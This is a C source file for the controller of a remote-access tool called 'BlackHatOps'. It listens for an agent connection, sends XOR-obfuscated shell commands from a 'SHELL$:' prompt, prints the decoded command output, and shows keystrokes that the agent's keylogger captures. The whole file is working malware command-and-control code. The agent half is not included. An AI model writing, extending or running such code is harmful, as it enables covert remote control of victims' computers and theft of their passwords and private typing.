/*
 * BlackHatOps controller (server).
 *
 * POSIX/Linux. Listens for one agent connection and sends commands using the
 * framing described in protocol.h. Each response is XOR-decoded before it
 * is printed; keylog events arrive as separate frame types.
 *
 * Build: gcc -Wall -Wextra -o server server.c
 * Usage: ./server [port]        (default port: 4444)
 */
#define _POSIX_C_SOURCE 200809L
#define _DEFAULT_SOURCE /* getifaddrs */

#include <arpa/inet.h>
#include <errno.h>
#include <ifaddrs.h>
#include <net/if.h>
#include <netinet/in.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/select.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <unistd.h>

#include "protocol.h"

static int send_all(int fd, const void *buf, size_t len)
{
    const char *p = (const char *)buf;
    size_t sent = 0;

    while (sent < len) {
        ssize_t n = send(fd, p + sent, len - sent, 0);
        if (n < 0 && errno == EINTR) {
            continue;
        }
        if (n <= 0) {
            return 0;
        }
        sent += (size_t)n;
    }
    return 1;
}

static int recv_all(int fd, void *buf, size_t len)
{
    char *p = (char *)buf;
    size_t got = 0;

    while (got < len) {
        ssize_t n = recv(fd, p + got, len - got, 0);
        if (n < 0 && errno == EINTR) {
            continue;
        }
        if (n <= 0) {
            return 0;
        }
        got += (size_t)n;
    }
    return 1;
}

static int send_command(int fd, const char *cmd)
{
    size_t len = strlen(cmd);
    unsigned char *payload;
    unsigned char header[BHO_FRAME_HEADER_SIZE];
    int ok;

    if (len > BHO_MAX_COMMAND) {
        fprintf(stderr, "[-] command too long\n");
        return 0;
    }

    payload = (unsigned char *)malloc(len ? len : 1);
    if (!payload) {
        return 0;
    }
    memcpy(payload, cmd, len);
    bho_xor_bytes(payload, len, (unsigned char)BHO_CMD_XOR_KEY);

    header[0] = BHO_FRAME_CMD;
    bho_store_u32_le(header + 1, (uint32_t)len);

    ok = send_all(fd, header, sizeof(header)) &&
         (len == 0 || send_all(fd, payload, len));
    free(payload);
    return ok;
}

/* Read one frame. Returns 1 on success, 0 if the connection ended or the
 * frame is malformed. On success the caller owns *payload. */
static int read_frame(int fd, unsigned char *type, unsigned char **payload, uint32_t *len)
{
    unsigned char header[BHO_FRAME_HEADER_SIZE];
    uint32_t n;
    unsigned char *buf;

    if (!recv_all(fd, header, sizeof(header))) {
        return 0;
    }
    *type = header[0];
    n = bho_load_u32_le(header + 1);
    if (n > BHO_MAX_RESPONSE) {
        fprintf(stderr, "[-] protocol error: frame too large\n");
        return 0;
    }

    buf = (unsigned char *)malloc((size_t)n + 1);
    if (!buf) {
        return 0;
    }
    if (n > 0 && !recv_all(fd, buf, n)) {
        free(buf);
        return 0;
    }
    buf[n] = '\0';
    *payload = buf;
    *len = n;
    return 1;
}

static void print_key_frame(unsigned char *payload, uint32_t len)
{
    bho_xor_bytes(payload, len, (unsigned char)BHO_RSP_XOR_KEY);
    printf("[key] %s\n", (const char *)payload);
    fflush(stdout);
}

/* Read frames until a BHO_FRAME_RSP arrives or the connection ends.
 * Keylog frames are printed as they arrive. Returns 1 on success. */
static int wait_for_response(int fd)
{
    for (;;) {
        unsigned char type;
        uint32_t len;
        unsigned char *payload;

        if (!read_frame(fd, &type, &payload, &len)) {
            return 0;
        }

        if (type == BHO_FRAME_KEY) {
            print_key_frame(payload, len);
            free(payload);
            continue;
        }
        if (type != BHO_FRAME_RSP) {
            fprintf(stderr, "[-] unexpected frame type %u\n", type);
            free(payload);
            return 0;
        }

        bho_xor_bytes(payload, len, (unsigned char)BHO_RSP_XOR_KEY);
        fputs((const char *)payload, stdout);
        if (len == 0 || payload[len - 1] != '\n') {
            fputc('\n', stdout);
        }
        fflush(stdout);
        free(payload);
        return 1;
    }
}

/* Print every IPv4 address this host has, so the user knows which address
 * to hand to the agent. */
static void print_local_ipv4_addresses(void)
{
    struct ifaddrs *ifaddr;
    struct ifaddrs *ifa;

    if (getifaddrs(&ifaddr) != 0) {
        return;
    }
    for (ifa = ifaddr; ifa != NULL; ifa = ifa->ifa_next) {
        char buf[INET_ADDRSTRLEN];
        struct sockaddr_in *sin;

        if (!ifa->ifa_addr || ifa->ifa_addr->sa_family != AF_INET) {
            continue;
        }
        sin = (struct sockaddr_in *)ifa->ifa_addr;
        if (inet_ntop(AF_INET, &sin->sin_addr, buf, sizeof(buf))) {
            printf("    interface %-12s %s\n", ifa->ifa_name, buf);
        }
    }
    freeifaddrs(ifaddr);
}

static int parse_port(const char *text, unsigned short *out)
{
    char *end = NULL;
    unsigned long value;

    errno = 0;
    value = strtoul(text, &end, 10);
    if (errno != 0 || end == text || *end != '\0' || value == 0 || value > 65535) {
        return 0;
    }
    *out = (unsigned short)value;
    return 1;
}

int main(int argc, char **argv)
{
    unsigned short port = BHO_SERVER_PORT;
    int listen_fd;
    int optval = 1;
    struct sockaddr_in server_address;

    /* Treat a peer disconnect as a normal send error instead of a fatal
     * SIGPIPE, so one dropped agent does not terminate the controller. */
    if (signal(SIGPIPE, SIG_IGN) == SIG_ERR) {
        perror("signal");
        return 1;
    }

    if (argc > 2) {
        fprintf(stderr, "usage: %s [port]\n", argv[0]);
        return 1;
    }
    if (argc == 2 && !parse_port(argv[1], &port)) {
        fprintf(stderr, "invalid port: %s\n", argv[1]);
        return 1;
    }

    listen_fd = socket(AF_INET, SOCK_STREAM, 0);
    if (listen_fd < 0) {
        perror("socket");
        return 1;
    }

    if (setsockopt(listen_fd, SOL_SOCKET, SO_REUSEADDR, &optval, sizeof(optval)) < 0) {
        perror("setsockopt");
        close(listen_fd);
        return 1;
    }

    memset(&server_address, 0, sizeof(server_address));
    server_address.sin_family = AF_INET;
    server_address.sin_addr.s_addr = htonl(INADDR_ANY);
    server_address.sin_port = htons(port);

    if (bind(listen_fd, (struct sockaddr *)&server_address, sizeof(server_address)) < 0) {
        perror("bind");
        close(listen_fd);
        return 1;
    }

    if (listen(listen_fd, 5) < 0) {
        perror("listen");
        close(listen_fd);
        return 1;
    }

    printf("[+] Server listening on port %u (all interfaces)\n", (unsigned)port);
    print_local_ipv4_addresses();
    fflush(stdout);

    for (;;) {
        struct sockaddr_in client_address;
        socklen_t client_length = sizeof(client_address);
        int client_fd;
        char buffer[BHO_MAX_COMMAND];

        client_fd = accept(listen_fd, (struct sockaddr *)&client_address, &client_length);
        if (client_fd < 0) {
            if (errno == EINTR) {
                continue;
            }
            perror("accept");
            break;
        }

        printf("[+] Connection from %s:%u\n",
               inet_ntoa(client_address.sin_addr),
               (unsigned)ntohs(client_address.sin_port));
        fflush(stdout);

        printf("SHELL$: ");
        fflush(stdout);

        for (;;) {
            fd_set rfds;
            struct timeval tv;
            int ready;

            FD_ZERO(&rfds);
            FD_SET(STDIN_FILENO, &rfds);
            FD_SET(client_fd, &rfds);
            tv.tv_sec = 0;
            tv.tv_usec = 200000;

            ready = select(client_fd + 1, &rfds, NULL, NULL, &tv);
            if (ready < 0) {
                if (errno == EINTR) {
                    continue;
                }
                perror("select");
                break;
            }
            if (ready == 0) {
                continue;
            }

            /* The agent can send frames while we sit at the prompt (key
             * events from the keylogger). Read them as they arrive instead
             * of only after the next command is sent. */
            if (FD_ISSET(client_fd, &rfds)) {
                unsigned char type;
                uint32_t len;
                unsigned char *payload;

                if (!read_frame(client_fd, &type, &payload, &len)) {
                    printf("\n[-] Connection lost\n");
                    break;
                }
                if (type == BHO_FRAME_KEY) {
                    print_key_frame(payload, len);
                } else if (type == BHO_FRAME_RSP) {
                    bho_xor_bytes(payload, len, (unsigned char)BHO_RSP_XOR_KEY);
                    fputs((const char *)payload, stdout);
                    if (len == 0 || payload[len - 1] != '\n') {
                        fputc('\n', stdout);
                    }
                    fflush(stdout);
                } else {
                    fprintf(stderr, "[-] unexpected frame type %u\n", type);
                }
                free(payload);
                printf("SHELL$: ");
                fflush(stdout);
            }

            if (FD_ISSET(STDIN_FILENO, &rfds)) {
                if (!fgets(buffer, sizeof(buffer), stdin)) {
                    /* EOF on stdin: ask the agent to quit and close. */
                    (void)send_command(client_fd, "q");
                    break;
                }

                buffer[strcspn(buffer, "\r\n")] = '\0';
                if (buffer[0] == '\0') {
                    printf("SHELL$: ");
                    fflush(stdout);
                    continue;
                }

                if (!send_command(client_fd, buffer)) {
                    printf("[-] Connection lost\n");
                    break;
                }

                if (strcmp(buffer, "q") == 0) {
                    break;
                }

                if (!wait_for_response(client_fd)) {
                    printf("[-] Connection lost\n");
                    break;
                }
                printf("SHELL$: ");
                fflush(stdout);
            }
        }

        close(client_fd);
    }

    close(listen_fd);
    return 0;
}
